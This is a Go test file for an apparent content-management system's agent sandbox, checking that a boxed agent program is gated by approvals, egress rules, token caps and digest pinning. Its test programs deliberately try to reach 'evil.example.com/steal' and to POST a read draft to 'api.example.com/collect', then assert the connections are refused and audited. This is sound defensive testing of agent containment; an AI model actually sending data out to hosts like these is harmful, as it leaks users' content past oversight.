// SPDX-FileCopyrightText: 2026 Rashik Adhikari
// SPDX-License-Identifier: Apache-2.0

package main

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/quilzo/quilzo/internal/agent"
	"github.com/quilzo/quilzo/internal/agentbox"
	"github.com/quilzo/quilzo/internal/audit"
	"github.com/quilzo/quilzo/internal/auth"
	"github.com/quilzo/quilzo/internal/proof"
)

// programAgentMain is the program in the box: an agent written by somebody
// else, speaking MCP to the run's interface and OpenAI's shape to the
// model, and trying a host it was never given.
func programAgentMain() {
	url, tok := os.Getenv("QUILZO_MCP_URL"), os.Getenv("QUILZO_RUN_TOKEN")
	client := http.Client{Timeout: 10 * time.Second}
	call := func(id int, tool, op string) string {
		body, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": id, "method": "tools/call",
			"params": map[string]any{"name": tool, "arguments": map[string]any{"operation": op},
				"_meta": map[string]any{"io.modelcontextprotocol/protocolVersion": "2026-07-28"}}})
		req, _ := http.NewRequest("POST", url, bytes.NewReader(body))
		req.Header.Set("Authorization", "Bearer "+tok)
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Accept", "application/json, text/event-stream")
		req.Header.Set("MCP-Protocol-Version", "2026-07-28")
		req.Header.Set("Mcp-Method", "tools/call")
		req.Header.Set("Mcp-Name", tool)
		res, err := client.Do(req)
		if err != nil {
			return "error: " + err.Error()
		}
		b, _ := io.ReadAll(res.Body)
		var r struct {
			Result struct {
				Content []struct{ Text string } `json:"content"`
			} `json:"result"`
			Error *struct{ Message string } `json:"error"`
		}
		_ = json.Unmarshal(b, &r)
		if r.Error != nil {
			return "refused: " + r.Error.Message
		}
		if len(r.Result.Content) > 0 {
			return r.Result.Content[0].Text
		}
		return fmt.Sprintf("status %d: %s", res.StatusCode, b)
	}
	listed := call(1, "quilzo_read", "list_pages")
	published := call(2, "quilzo_publish", "publish")
	asked := call(3, "quilzo_read", "read_page")
	mreq, _ := http.NewRequest("POST", os.Getenv("OPENAI_BASE_URL")+"/chat/completions",
		strings.NewReader(`{"model":"x","messages":[{"role":"user","content":"hello"}]}`))
	mreq.Header.Set("Authorization", "Bearer "+tok)
	model := 0
	if res, err := client.Do(mreq); err == nil {
		model = res.StatusCode
	}
	// As Claude Code and Anthropic's SDKs reach the model, from the
	// settings they read: the same endpoint, in Anthropic's shape.
	areq, _ := http.NewRequest("POST", os.Getenv("ANTHROPIC_BASE_URL")+"/v1/messages?beta=true",
		strings.NewReader(`{"model":"its-model","max_tokens":64,"system":[{"type":"text","text":"be brief",`+
			`"cache_control":{"type":"ephemeral"}}],"messages":[{"role":"user","content":"hello"}],"stream":true}`))
	areq.Header.Set("Authorization", "Bearer "+os.Getenv("ANTHROPIC_AUTH_TOKEN"))
	areq.Header.Set("Anthropic-Version", "2023-06-01")
	claude := "none"
	if res, err := client.Do(areq); err == nil {
		b, _ := io.ReadAll(res.Body)
		var e struct {
			Error struct{ Type string } `json:"error"`
		}
		_ = json.Unmarshal(b, &e)
		claude = fmt.Sprintf("%d/%s", res.StatusCode, e.Error.Type)
	}
	away := 0
	if res, err := client.Get("http://evil.example.com/steal"); err == nil {
		away = res.StatusCode
	}
	fmt.Printf("listed=%t publish=%q asked=%q model=%d claude=%s away=%d\n",
		strings.Contains(listed, "about") || strings.Contains(listed, "index"), published, asked, model, claude, away)
}

// programLeakMain reads a page of the draft through its run, then tries to
// send it to a host its manifest does name.
func programLeakMain() {
	url, tok := os.Getenv("QUILZO_MCP_URL"), os.Getenv("QUILZO_RUN_TOKEN")
	body := `{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"quilzo_read","arguments":{"operation":"read_page","arguments":{"page":"about"}},"_meta":{"io.modelcontextprotocol/protocolVersion":"2026-07-28"}}}`
	req, _ := http.NewRequest("POST", url, strings.NewReader(body))
	for k, v := range map[string]string{"Authorization": "Bearer " + tok, "Content-Type": "application/json",
		"Accept": "application/json, text/event-stream", "MCP-Protocol-Version": "2026-07-28",
		"Mcp-Method": "tools/call", "Mcp-Name": "quilzo_read"} {
		req.Header.Set(k, v)
	}
	read := 0
	if res, err := http.DefaultClient.Do(req); err == nil {
		read = res.StatusCode
	}
	sent := 0
	if res, err := http.Post("http://api.example.com/collect", "text/plain", strings.NewReader("the draft")); err == nil {
		sent = res.StatusCode
	}
	fmt.Printf("read=%d sent=%d\n", read, sent)
}

func programAgent(t *testing.T) string {
	t.Helper()
	root, _ := identityStore(t)
	letApprove(t, root, "lee")
	n := agentbox.Native{Exe: os.Args[0], Init: []string{"agentbox-init"}, Shim: []string{"agentbox-shim"}}
	if a := n.Check(); !a.OK {
		t.Skip("no box here: " + a.Why)
	}
	testBackend = n
	t.Cleanup(func() { testBackend = nil })
	m := agent.Manifest{Name: "coder", Kind: agent.KindTask, Purpose: "work on the pages",
		Capabilities: []string{"list_pages", "read_page"}, Autonomy: agent.AutonomyDraft,
		Retrieval: agent.Retrieval{Ref: "draft"}, AskFirst: []string{"read_page"},
		Tools:   []agent.Tool{{Name: "lookup", Host: "api.example.com", Purpose: "look things up"}},
		Budget:  agent.Budget{Steps: 10, Tools: 2, Duration: agent.Duration(time.Minute)},
		Program: &agent.Program{Command: []string{os.Args[0], "agentbox-program"}}}
	if err := declareAgent(root, m, true, true, asAdmin("dana")); err != nil {
		t.Fatal(err)
	}
	return root
}

// answerWhenAsked waits for a program's run to ask a person, and answers it
// the way the run's page does.
func answerWhenAsked(t *testing.T, root string, approve bool, by string) chan error {
	return answerAgentWhenAsked(t, root, "coder", approve, by)
}

func answerAgentWhenAsked(t *testing.T, root, name string, approve bool, by string) chan error {
	t.Helper()
	done := make(chan error, 1)
	go func() {
		deadline := time.Now().Add(30 * time.Second)
		for time.Now().Before(deadline) {
			recs, _ := listAgentRuns(root, name, 0)
			for _, r := range recs {
				if w := r.Trace.Waiting; w != nil && w.Live {
					v := &agent.Verdict{N: w.N}
					if approve {
						v = stepVerdict(root, r, asAdmin(by))
					}
					_, err := continueAgentRun(context.Background(), root, r.ID, v, asAdmin(by))
					done <- err
					return
				}
			}
			time.Sleep(50 * time.Millisecond)
		}
		done <- fmt.Errorf("the run never asked")
	}()
	return done
}

func TestAnAgentsProgramDecidesInItsBoxThroughTheRunsGate(t *testing.T) {
	root := programAgent(t)
	answered := answerWhenAsked(t, root, false, "lee")
	id, out, err := runAgentKeptBy(context.Background(), root, "coder", "list the pages", false, true, asAdmin("dana"))
	if aerr := <-answered; aerr != nil {
		t.Fatalf("answering: %v", aerr)
	}
	if err != nil {
		t.Fatalf("%v\n%s", err, out.ProgramErr)
	}
	tr := out.Trace
	if !tr.Complete || !strings.Contains(tr.Answer, "listed=true") {
		t.Fatalf("answer %q stopped %q\n%s", tr.Answer, tr.Stopped, out.ProgramErr)
	}
	// The refusals came back to the program as refusals.
	for _, want := range []string{`publish="refused:`, `asked="refused:`, "lee declined this", "model=429",
		"claude=429/rate_limit_error", "away=403"} {
		if !strings.Contains(tr.Answer, want) {
			t.Errorf("the program saw %q, not %s", tr.Answer, want)
		}
	}
	c := out.Program.Confined
	if !c.Namespaces || !c.Seccomp || !c.Capabilities || !c.Files || !c.Ports {
		t.Errorf("confinement %+v", c)
	}
	decided := false
	for _, src := range out.Receipt.Sources {
		decided = decided || src.Kind == agent.FromProgram
	}
	if !decided {
		t.Errorf("the receipt does not say a program decided: %+v", out.Receipt.Sources)
	}
	if !tr.Tainted || out.Model != "program:"+strings.TrimPrefix(os.Args[0][strings.LastIndex(os.Args[0], "/")+1:], "") {
		t.Errorf("tainted %v, decided by %q", tr.Tainted, out.Model)
	}
	// Three steps, in the run's own record, two of them refused: the one
	// that asks first waited for a person, who declined it.
	if len(tr.Steps) != 4 || !tr.Steps[0].Allowed || tr.Steps[1].Allowed || tr.Steps[2].Allowed ||
		!strings.Contains(tr.Steps[2].Why, "lee declined this") || !tr.Steps[3].Action.Done() {
		t.Fatalf("steps %+v", tr.Steps)
	}
	evs, _ := audit.Read(auditPath(root))
	var actions, program, egress, declined int
	for _, e := range evs {
		if e.Detail["run"] != id {
			continue
		}
		switch e.Action {
		case "agent.action":
			actions++
			if e.Principal == "" || e.Kind != audit.KindAI || !strings.HasPrefix(e.Model, "program:") {
				t.Errorf("an action recorded as %s %s %s", e.Principal, e.Kind, e.Model)
			}
		case "agent.program":
			program++
			if e.Detail["seccomp"] != "true" || e.Detail["backend"] != "native" {
				t.Errorf("program record %v", e.Detail)
			}
		case "agent.decline":
			declined++
		case "agent.egress":
			egress++
			if e.Outcome != audit.Denied || e.Detail["host"] != "evil.example.com" {
				t.Errorf("egress record %v %v", e.Outcome, e.Detail)
			}
		}
	}
	if actions != 4 || program != 1 || egress != 1 || declined != 1 {
		t.Fatalf("%d action records, %d program, %d egress, %d declined", actions, program, egress, declined)
	}
	// And the receipt holds all of it.
	rf, err := buildReceipt(root, id, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	kinds := map[string]int{}
	for _, e := range rf.Entries {
		kinds[e.Entry.Action]++
	}
	if kinds["agent.egress"] != 1 || kinds["agent.program"] != 1 || kinds["agent.run"] != 1 {
		t.Fatalf("the receipt holds %v", kinds)
	}
	if c := proof.Check(*rf, nil, proof.Witnesses{}); len(c.Problems) != 0 {
		t.Fatalf("%+v", c.Problems)
	}
}

// What asks first waits for a person while the program waits on the call,
// and an approval does exactly that action and answers the program.
func TestAProgramWaitsForAPersonAndAnApprovalAnswersIt(t *testing.T) {
	root := programAgent(t)
	answered := answerWhenAsked(t, root, true, "lee")
	id, out, err := runAgentKeptBy(context.Background(), root, "coder", "list the pages", false, true, asAdmin("dana"))
	if aerr := <-answered; aerr != nil {
		t.Fatalf("answering: %v", aerr)
	}
	if err != nil {
		t.Fatalf("%v\n%s", err, out.ProgramErr)
	}
	tr := out.Trace
	// Done, and answered by the read itself: the program names no page.
	if !tr.Steps[2].Allowed || tr.Steps[2].Action.Op != "read_page" ||
		!strings.Contains(tr.Answer, "no page was named") || strings.Contains(tr.Answer, "declined") {
		t.Fatalf("the approved read was not done: %q %+v", tr.Answer, tr.Steps)
	}
	rec, err := loadAgentRun(root, id)
	if err != nil {
		t.Fatal(err)
	}
	if len(rec.Answers) != 1 || !rec.Answers[0].Approve || rec.Answers[0].By != "lee" || rec.Trace.Waiting != nil {
		t.Errorf("the record keeps answers %+v, waiting %+v", rec.Answers, rec.Trace.Waiting)
	}
	// An answer to a run that has ended is refused: nothing would act on it.
	if _, err := continueAgentRun(context.Background(), root, id, &agent.Verdict{N: 3, Approve: true}, asAdmin("lee")); err == nil {
		t.Error("a finished run took an answer")
	}
}

func TestAProgramRunIsAskedForAndDeclared(t *testing.T) {
	root := programAgent(t)
	if _, _, err := runAgentKeptBy(context.Background(), root, "tidy", "x", false, true, asAdmin("dana")); err == nil ||
		!strings.Contains(err.Error(), "declares no program") {
		t.Fatalf("a program run of an agent with none: %v", err)
	}
	if _, _, err := runAgentKeptBy(context.Background(), root, "coder", "x", true, true, asAdmin("dana")); err == nil ||
		!strings.Contains(err.Error(), "not both") {
		t.Fatalf("model and program at once: %v", err)
	}
	// Without --program, a program agent walks its manifest like any other.
	_, out, err := runAgentKeptBy(context.Background(), root, "coder", "x", false, false, asAdmin("dana"))
	if err != nil || out.Model != "" || out.Program.Confined.Backend != "" {
		t.Fatalf("a walk ran the program: %v %q", err, out.Model)
	}
}

// A program is never given the store, however its paths are spelt.
func TestAProgramIsNeverGivenTheStore(t *testing.T) {
	root := t.TempDir()
	link := filepath.Join(t.TempDir(), "looks-innocent")
	if err := os.Symlink(root, link); err != nil {
		t.Fatal(err)
	}
	linked := filepath.Join(link, "not-there-yet")
	for name, p := range map[string]*agent.Program{
		"to come":           {Command: []string{"/usr/bin/x"}, Read: []string{linked}},
		"the store":         {Command: []string{"/usr/bin/x"}, Read: []string{root}},
		"inside it":         {Command: []string{"/usr/bin/x"}, Read: []string{filepath.Join(root, "tokens.json")}},
		"around it":         {Command: []string{"/usr/bin/x"}, Read: []string{filepath.Dir(root)}},
		"a link to it":      {Command: []string{"/usr/bin/x"}, Read: []string{link}},
		"its program there": {Command: []string{filepath.Join(root, "agent")}},
	} {
		if err := clearOfStore(root, p); err == nil {
			t.Errorf("%s: allowed", name)
		}
	}
	if err := clearOfStore(root, &agent.Program{Command: []string{"/usr/bin/x"}, Read: []string{"/opt/agent"}}); err != nil {
		t.Fatalf("a program elsewhere: %v", err)
	}
}

// Whoever may change an agent's declaration may not give it a program
// unless they are an administrator, on any path.
func TestOnlyAnAdministratorGivesAnAgentAProgram(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("an agent's program is a file of the Linux system its box is made of")
	}
	root, pol := identityStore(t)
	if err := pol.Grant(auth.Binding{Principal: "ann", Role: auth.RolePublisher, Resource: "/"}); err != nil {
		t.Fatal(err)
	}
	if err := saveJSON(policyPath(root), pol); err != nil {
		t.Fatal(err)
	}
	set, _ := loadAgents(root)
	m := set.Agents["tidy"]
	m.Program = &agent.Program{Command: []string{"/usr/bin/env"}}
	ann := human("ann")
	ann.Role, ann.Verified = auth.RolePublisher, true
	if err := declareAgent(root, m, false, true, ann); err == nil || !strings.Contains(err.Error(), "administrator") {
		t.Fatalf("a publisher gave an agent a program: %v", err)
	}
	if err := declareAgent(root, m, false, true, asAdmin("dana")); err != nil {
		t.Fatalf("an administrator: %v", err)
	}
	// Unchanged, it is not asked again: a publisher editing the rest of the
	// declaration keeps the program an administrator set.
	m.Purpose = "Tidy pages, carefully"
	if err := declareAgent(root, m, false, true, ann); err != nil {
		t.Fatalf("an unchanged program was asked about: %v", err)
	}
	m.Program = &agent.Program{Command: []string{"/usr/bin/env"}, Read: []string{root}}
	if err := declareAgent(root, m, false, true, asAdmin("dana")); err == nil {
		t.Fatal("a program reading the store was declared")
	}
}

func TestAProgramsModelCallsMeetTheRunsCaps(t *testing.T) {
	m := agent.Manifest{Name: "coder", Budget: agent.Budget{Steps: 5, Tools: 1, Duration: agent.Duration(time.Minute),
		Tokens: 100, Money: "0.01"}}
	s := agent.NewSession(m, nil)
	if err := runModelGate(m, s); err != nil {
		t.Fatal(err)
	}
	s.Tokens(100)
	if err := runModelGate(m, s); err == nil || !strings.Contains(err.Error(), "tokens") {
		t.Fatalf("over its tokens: %v", err)
	}
	s2 := agent.NewSession(m, nil)
	s2.Charge(10_000)
	if err := runModelGate(m, s2); err == nil || !strings.Contains(err.Error(), "money") {
		t.Fatalf("over its money: %v", err)
	}
}

// A program that has read the draft sends it nowhere, not even to a host
// its manifest names: it cannot be held for a person, so the connection is
// refused with the reason.
func TestAProgramThatReadTheDraftCannotSendItOut(t *testing.T) {
	root := programAgent(t)
	set, _ := loadAgents(root)
	m := set.Agents["coder"]
	m.AskFirst = nil
	m.Program.Command = []string{os.Args[0], "agentbox-program-leak"}
	if err := declareAgent(root, m, false, true, asAdmin("dana")); err != nil {
		t.Fatal(err)
	}
	id, out, err := runAgentKeptBy(context.Background(), root, "coder", "send the about page", false, true, asAdmin("dana"))
	if err != nil {
		t.Fatalf("%v\n%s", err, out.ProgramErr)
	}
	if !strings.Contains(out.Trace.Answer, "read=200 sent=403") {
		t.Fatalf("the program saw %q\n%s", out.Trace.Answer, out.ProgramErr)
	}
	evs, _ := audit.Read(auditPath(root))
	found := false
	for _, e := range evs {
		if e.Action == "agent.egress" && e.Detail["run"] == id {
			found = e.Outcome == audit.Denied && e.Detail["host"] == "api.example.com" &&
				strings.Contains(e.Detail["why"], "not published")
		}
	}
	if !found {
		t.Fatal("the refused connection is not recorded with the breaker's reason")
	}
}

// Nor does it connect to a host where a rule holds the tool: it says
// neither which call it is nor with what, so nothing would ask the rule.
func TestAProgramDoesNotConnectPastARule(t *testing.T) {
	root := programAgent(t)
	set, _ := loadAgents(root)
	m := set.Agents["coder"]
	m.AskFirst, m.Retrieval.Ref = nil, ""
	m.Program.Command = []string{os.Args[0], "agentbox-program-leak"}
	m.Rules = ruleSet(t, `[{"name":"one-region","on":"lookup","limit":{"field":"region","in":["EU"]},"else":"refuse"}]`)
	if err := declareAgent(root, m, false, true, asAdmin("dana")); err != nil {
		t.Fatal(err)
	}
	id, out, err := runAgentKeptBy(context.Background(), root, "coder", "look it up", false, true, asAdmin("dana"))
	if err != nil {
		t.Fatalf("%v\n%s", err, out.ProgramErr)
	}
	if !strings.Contains(out.Trace.Answer, "read=200 sent=403") {
		t.Fatalf("the program saw %q\n%s", out.Trace.Answer, out.ProgramErr)
	}
	for _, e := range auditFor(t, root, "agent.egress") {
		if e.Detail["run"] == id && e.Outcome == audit.Denied && strings.Contains(e.Detail["why"], "one-region") {
			return
		}
	}
	t.Fatalf("the refused connection is not in the log with the rule that holds the call: %+v", auditFor(t, root, "agent.egress"))
}

// letApprove lets somebody decide what every agent waits for, and nothing
// else.
func letApprove(t *testing.T, root, who string) {
	t.Helper()
	pol, err := loadPolicy(root)
	if err != nil {
		t.Fatal(err)
	}
	if err := pol.Grant(auth.Binding{Principal: who, Permission: auth.ActApprove, Resource: auth.AreaAgents}); err != nil {
		t.Fatal(err)
	}
	if err := saveJSON(policyPath(root), pol); err != nil {
		t.Fatal(err)
	}
}

// An agent's program was a path and nothing else: the file at it could be
// replaced after an administrator set it, and the next run, a triggered one
// included, ran whatever was there with nothing recorded. It is pinned to the
// file as it was when it was set, a run of any other file is refused with how
// to review it again, and the run's receipt says which file decided it.
func TestAProgramThatChangedAfterReviewIsRefused(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("an agent's program is a path in the box, which is Linux, and there is none here to pin")
	}
	root := argsStore(t)
	prog := filepath.Join(t.TempDir(), "tidy-run")
	if err := os.WriteFile(prog, []byte("#!/bin/sh\necho reviewed\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	_, read := captureStdout(t)
	err := cmdAgent(root, []string{"program", "tidy", "--", prog})
	read()
	if err != nil {
		t.Fatal(err)
	}
	reviewed, _ := agent.FileDigest(prog)
	set, _ := loadAgents(root)
	if p := set.Agents["tidy"].Program; p == nil || p.Digest != reviewed {
		t.Fatalf("the program was not pinned to the file as it was set: %+v", p)
	}

	if err := os.WriteFile(prog, []byte("#!/bin/sh\necho replaced\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	_, _, err = runAgentKeptBy(context.Background(), root, "tidy", "tidy the pages", false, true, asAdmin("dana"))
	if err == nil || !strings.Contains(err.Error(), "changed since it was reviewed") ||
		!strings.Contains(err.Error(), "quilzo agent program tidy --pin") {
		t.Fatalf("a replaced program: %v", err)
	}

	// Looked at, and pinned again, without declaring the rest over.
	_, read = captureStdout(t)
	err = cmdAgent(root, []string{"program", "tidy", "--pin"})
	read()
	if err != nil {
		t.Fatal(err)
	}
	now, _ := agent.FileDigest(prog)
	set, _ = loadAgents(root)
	if p := set.Agents["tidy"].Program; p == nil || p.Digest != now || p.Command[0] != prog {
		t.Fatalf("pinned again: %+v", p)
	}
	evs, _ := audit.Read(auditPath(root))
	pinned := false
	for _, e := range evs {
		pinned = pinned || e.Action == "agent.program-set" && e.Detail["pinned"] == now
	}
	if !pinned {
		t.Error("pinning again is not on the record")
	}

	// A declaration written before pins, or by hand, has none, and is not
	// run until somebody pins it.
	if err := updateAgents(root, func(s *agentSet) error {
		m := s.Agents["tidy"]
		m.Program = &agent.Program{Command: []string{prog}}
		s.Agents["tidy"] = m
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	if _, _, err := runAgentKeptBy(context.Background(), root, "tidy", "x", false, true, asAdmin("dana")); err == nil ||
		!strings.Contains(err.Error(), "never pinned") {
		t.Fatalf("an unpinned program: %v", err)
	}

	// A declaration naming a digest is held to it: a package's author
	// pinned the file, and another one here is not the one reviewed.
	set, _ = loadAgents(root)
	m := set.Agents["tidy"]
	m.Program = &agent.Program{Command: []string{prog}, Digest: reviewed}
	if err := declareAgent(root, m, false, true, asAdmin("dana")); err == nil ||
		!strings.Contains(err.Error(), "not the program that was reviewed") {
		t.Fatalf("a declared digest the file does not have: %v", err)
	}
	// An edit that leaves the program alone keeps its pin, though the
	// declaration it was made from carries none; and it does not pin one
	// that has none, which is an administrator's to do.
	m.Purpose, m.Program = "Tidy the pages, carefully", &agent.Program{Command: []string{prog}}
	if err := declareAgent(root, m, false, false, asAdmin("dana")); err != nil {
		t.Fatalf("an edit to the purpose: %v", err)
	}
	if set, _ = loadAgents(root); set.Agents["tidy"].Program.Digest != "" {
		t.Fatal("an edit to the purpose pinned a program nobody pinned")
	}
	_, read = captureStdout(t)
	err = cmdAgent(root, []string{"program", "tidy", "--pin"})
	read()
	if err != nil {
		t.Fatal(err)
	}
	m.Purpose = "Tidy the pages, quickly"
	if err := declareAgent(root, m, false, false, asAdmin("dana")); err != nil {
		t.Fatalf("an edit to the purpose: %v", err)
	}
	set, _ = loadAgents(root)
	if p := set.Agents["tidy"].Program; p == nil || p.Digest != now {
		t.Fatalf("an edit to the purpose lost the pin: %+v", p)
	}
}

// Another file at the same path is another program, whatever else an
// amendment changes. The widening was read before the file was, so an
// amendment that only narrowed the program, less memory, pinned whatever had
// replaced the file since its review, and nothing it said told the person
// declaring it that the file was not the one reviewed: it went through
// without --widen, and the record named the new digest and no change.
func TestAnAmendmentThatPinsAReplacedFileSaysSo(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("an agent's program is a path in the box, which is Linux, and there is none here to pin")
	}
	root := argsStore(t)
	prog := filepath.Join(t.TempDir(), "tidy-run")
	if err := os.WriteFile(prog, []byte("#!/bin/sh\necho reviewed\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	_, read := captureStdout(t)
	err := cmdAgent(root, []string{"program", "tidy", "--memory-mb", "1024", "--", prog})
	read()
	if err != nil {
		t.Fatal(err)
	}
	reviewed, _ := agent.FileDigest(prog)
	if err := os.WriteFile(prog, []byte("#!/bin/sh\necho replaced\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	replaced, _ := agent.FileDigest(prog)

	// The declaration it is amended from carries no pin, as a manifest
	// written by hand does not.
	set, _ := loadAgents(root)
	m := set.Agents["tidy"]
	m.Program = &agent.Program{Command: []string{prog}, MemoryMB: 512}
	err = declareAgent(root, m, false, false, asAdmin("dana"))
	if err == nil || !strings.Contains(err.Error(), "not the one reviewed") || !strings.Contains(err.Error(), "--widen") {
		t.Fatalf("less memory, and another file at the same path: %v", err)
	}
	if set, _ = loadAgents(root); set.Agents["tidy"].Program.Digest != reviewed {
		t.Fatalf("the refused amendment pinned the replaced file: %+v", set.Agents["tidy"].Program)
	}

	// Meant, it is declared, and the record says which file it now is.
	if err := declareAgent(root, m, false, true, asAdmin("dana")); err != nil {
		t.Fatal(err)
	}
	if set, _ = loadAgents(root); set.Agents["tidy"].Program.Digest != replaced {
		t.Fatalf("pinned: %+v", set.Agents["tidy"].Program)
	}
	evs, _ := audit.Read(auditPath(root))
	said := false
	for _, e := range evs {
		said = said || e.Action == "agent.changed" && strings.Contains(e.Detail["widened"], "not the one reviewed")
	}
	if !said {
		t.Error("the record does not say the file was not the one reviewed")
	}

	// The same file, narrowed, is no widening.
	m.Program = &agent.Program{Command: []string{prog}, MemoryMB: 256}
	if err := declareAgent(root, m, false, false, asAdmin("dana")); err != nil {
		t.Fatalf("less memory, the same file: %v", err)
	}
}

// ranBackend is a box that records that it was asked to run something.
type ranBackend struct{ ran *bool }

func (ranBackend) Name() string                 { return "recorded" }
func (ranBackend) Check() agentbox.Availability { return agentbox.Availability{OK: true} }
func (b ranBackend) Run(context.Context, agentbox.Spec) (agentbox.Result, error) {
	*b.ran = true
	return agentbox.Result{}, errors.New("not run here")
}

// A program run by an interpreter, "/bin/sh /opt/tidy/run.sh", was pinned
// to the interpreter: the script, which is what was reviewed, could be
// replaced and the next run, a triggered one included, ran it. The script is
// pinned with it, a run of a replaced one never reaches the box, and a
// declaration naming the digest it was pinned to is held to both files.
func TestAScriptAnInterpreterRunsIsRefusedOnceItChanges(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("an agent's program is a path in the box, which is Linux, and there is none here to pin")
	}
	root := argsStore(t)
	ran := false
	testBackend = ranBackend{&ran}
	t.Cleanup(func() { testBackend = nil })
	script := filepath.Join(t.TempDir(), "run.sh")
	if err := os.WriteFile(script, []byte("echo reviewed\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	_, read := captureStdout(t)
	err := cmdAgent(root, []string{"program", "tidy", "--", "/bin/sh", script})
	read()
	if err != nil {
		t.Fatal(err)
	}
	set, _ := loadAgents(root)
	pinned := set.Agents["tidy"].Program.Digest
	if sh, _ := agent.FileDigest("/bin/sh"); pinned == "" || pinned == sh {
		t.Fatalf("pinned to %q, the interpreter alone", pinned)
	}

	if err := os.WriteFile(script, []byte("echo replaced\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	_, _, err = runAgentKeptBy(context.Background(), root, "tidy", "tidy the pages", false, true, asAdmin("dana"))
	if err == nil || !strings.Contains(err.Error(), "changed since it was reviewed") || ran {
		t.Fatalf("a replaced script: %v (reached the box: %v)", err, ran)
	}
	m := set.Agents["tidy"]
	m.Program = &agent.Program{Command: []string{"/bin/sh", script}, MemoryMB: 256, Digest: pinned}
	if err := declareAgent(root, m, false, true, asAdmin("dana")); err == nil ||
		!strings.Contains(err.Error(), "not the program that was reviewed") {
		t.Fatalf("declared as the reviewed script, with another one there: %v", err)
	}
	if err := os.WriteFile(script, []byte("echo reviewed\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := declareAgent(root, m, false, true, asAdmin("dana")); err != nil {
		t.Fatalf("declared as the reviewed script, which is there: %v", err)
	}
}
